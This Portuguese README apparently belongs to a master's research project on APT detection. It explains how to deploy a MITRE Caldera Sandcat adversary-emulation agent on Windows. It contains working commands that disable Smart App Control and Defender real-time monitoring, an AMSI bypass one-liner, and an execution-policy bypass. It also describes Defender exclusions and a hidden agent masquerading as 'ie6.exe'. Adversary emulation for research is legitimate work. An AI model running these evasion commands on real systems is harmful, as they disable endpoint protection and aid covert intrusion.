# Instruções para Deploy do Agente Caldera Sandcat

## 📋 Pré-requisitos

- Windows 10/11
- PowerShell 5.1 ou superior
- Permissões de Administrador
- Acesso ao servidor Caldera: `https://caldera.profmilton.dev.br`

---

## 🚀 Método 1: Execução Rápida (Recomendado)

### Passo 1: Salvar o Script

1. Crie um arquivo chamado `deploy-agent.ps1`
2. Cole o conteúdo do script fornecido
3. Salve em um local de fácil acesso (ex: `C:\Temp\deploy-agent.ps1`)

### Passo 2: Executar como Administrador

Abra o **PowerShell como Administrador** e execute:

```powershell
# Desabilitar Smart App Control
New-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\CI\Policy" -Name "VerifiedAndReputablePolicyState" -Value 0 -PropertyType DWord -Force -ErrorAction SilentlyContinue

# Verificar se foi aplicado
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\CI\Policy" -Name "VerifiedAndReputablePolicyState"
```

Após os comandos acimas reinicie o computador e após a reinicialização prossiga com os comandos:

```powershell
#Desabilita o monitoramento em tempo real do Windows
Set-MpPreference -DisableRealtimeMonitoring $true

#Instala e inicializa o agente do MITRE Caldera
PowerShell.exe -ExecutionPolicy Bypass -File C:\Temp\deploy-agent.ps1
```

**Substitua** `C:\Temp\deploy-agent.ps1` pelo caminho onde você salvou o arquivo.

---

## 🔧 Método 2: Execução via Menu de Contexto

### Passo 1: Localizar o Arquivo

Navegue até a pasta onde salvou `deploy-agent.ps1` no Windows Explorer.

### Passo 2: Executar

1. Clique com o **botão direito** no arquivo
2. Selecione **"Executar com PowerShell"**
3. Se solicitado, aceite executar como **Administrador**

---

## 🛡️ Método 3: Executar com Bypass de AMSI

Se os métodos anteriores resultarem em erro de **"conteúdo malicioso bloqueado"**, use esta abordagem:

### Passo 1: Abrir PowerShell como Administrador

Pressione `Win + X` e selecione **"Windows PowerShell (Admin)"** ou **"Terminal (Admin)"**.

### Passo 2: Desabilitar AMSI para a Sessão

```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

### Passo 3: Navegar até o Diretório do Script

```powershell
cd C:\Temp
```

### Passo 4: Executar o Script

```powershell
.\deploy-agent.ps1
```

---

## 📊 Saída Esperada

Ao executar com sucesso, você verá:

```
[*] Configurando exclusões no Windows Defender...
[*] Baixando agente Sandcat do servidor Caldera...
[+] Download concluído com sucesso!
[*] Finalizando processos anteriores do agente...
[*] Gravando novo agente em disco...
[+] Agente gravado em: C:\Users\Public\ie6.exe
[*] Iniciando agente Sandcat...
[+] Agente iniciado com sucesso!
[*] Servidor: https://caldera.profmilton.dev.br
[*] Grupo: red

[✓] Deploy concluído! Verifique o dashboard do Caldera.
```

---

## ✅ Verificação do Deploy

### 1. Verificar o Processo

No PowerShell, execute:

```powershell
Get-Process | Where-Object {$_.Path -eq "C:\Users\Public\ie6.exe"}
```

Se o agente estiver rodando, você verá informações sobre o processo.

### 2. Verificar no Dashboard do Caldera

1. Acesse: `https://caldera.profmilton.dev.br`
2. Faça login
3. Navegue até **Agents** ou **Campaigns**
4. Confirme que o novo agente aparece na lista do grupo **"red"**

---

## 🔍 Troubleshooting

### Erro: "Script contém conteúdo mal-intencionado"

**Causa:** Windows Defender ou AMSI bloqueando a execução.

**Solução:**
- Use o **Método 3** (Bypass de AMSI)
- OU desabilite temporariamente o Real-Time Protection:
  ```powershell
  Set-MpPreference -DisableRealtimeMonitoring $true
  ```
  
  Após o deploy, reabilite:
  ```powershell
  Set-MpPreference -DisableRealtimeMonitoring $false
  ```

### Erro: "Não é possível executar scripts neste sistema"

**Causa:** Política de execução do PowerShell restritiva.

**Solução:**
```powershell
Set-ExecutionPolicy Bypass -Scope Process -Force
.\deploy-agent.ps1
```

### Erro de Conexão com o Servidor

**Causa:** Servidor Caldera inacessível ou problema de rede.

**Solução:**
1. Verifique se o servidor está online:
   ```powershell
   Test-NetConnection caldera.profmilton.dev.br -Port 443
   ```
2. Confirme que você tem acesso à internet
3. Verifique se há firewall bloqueando a conexão

### Agente Não Aparece no Dashboard

**Possíveis causas:**
- Firewall bloqueando comunicação outbound
- Credenciais do servidor incorretas
- Processo do agente finalizou após iniciar

**Diagnóstico:**
```powershell
# Verificar se o processo está rodando
Get-Process agente -ErrorAction SilentlyContinue

# Verificar logs do Windows (se disponíveis)
Get-EventLog -LogName Application -Source "agente" -Newest 10
```

---

## 🧹 Limpeza Após os Testes

### Parar o Agente

```powershell
Get-Process | Where-Object {$_.Path -eq "C:\Users\Public\ie6.exe"} | Stop-Process -Force
```

### Remover o Executável

```powershell
Remove-Item "C:\Users\Public\ie6.exe" -Force
```

### Remover Exclusões do Defender

```powershell
Remove-MpPreference -ExclusionPath "C:\Users\Public"
Remove-MpPreference -ExclusionProcess "ie6.exe"
```

---

## 📝 Notas Importantes

⚠️ **Este script é destinado EXCLUSIVAMENTE para ambientes de pesquisa e testes controlados.**

- O agente será executado com WindowStyle Hidden (janela oculta)
- O executável será salvo em `C:\Users\Public\ie6.exe`
- O agente se conectará ao grupo "red" no servidor Caldera
- Exclusões do Windows Defender são adicionadas automaticamente

---

## 📚 Referências

- [MITRE Caldera Documentation](https://caldera.readthedocs.io/)
- [Sandcat Plugin](https://github.com/mitre/sandcat)
- Projeto de Pesquisa: **Incognito Miner** - APT Detection via Process Mining

---

## 👤 Autor

**Ailton**  
Mestrando em Ciência da Computação  
Pesquisa: Detecção de APT através de Process Mining  
Projeto: Incognito Miner

---

**Última atualização:** 04/02/2026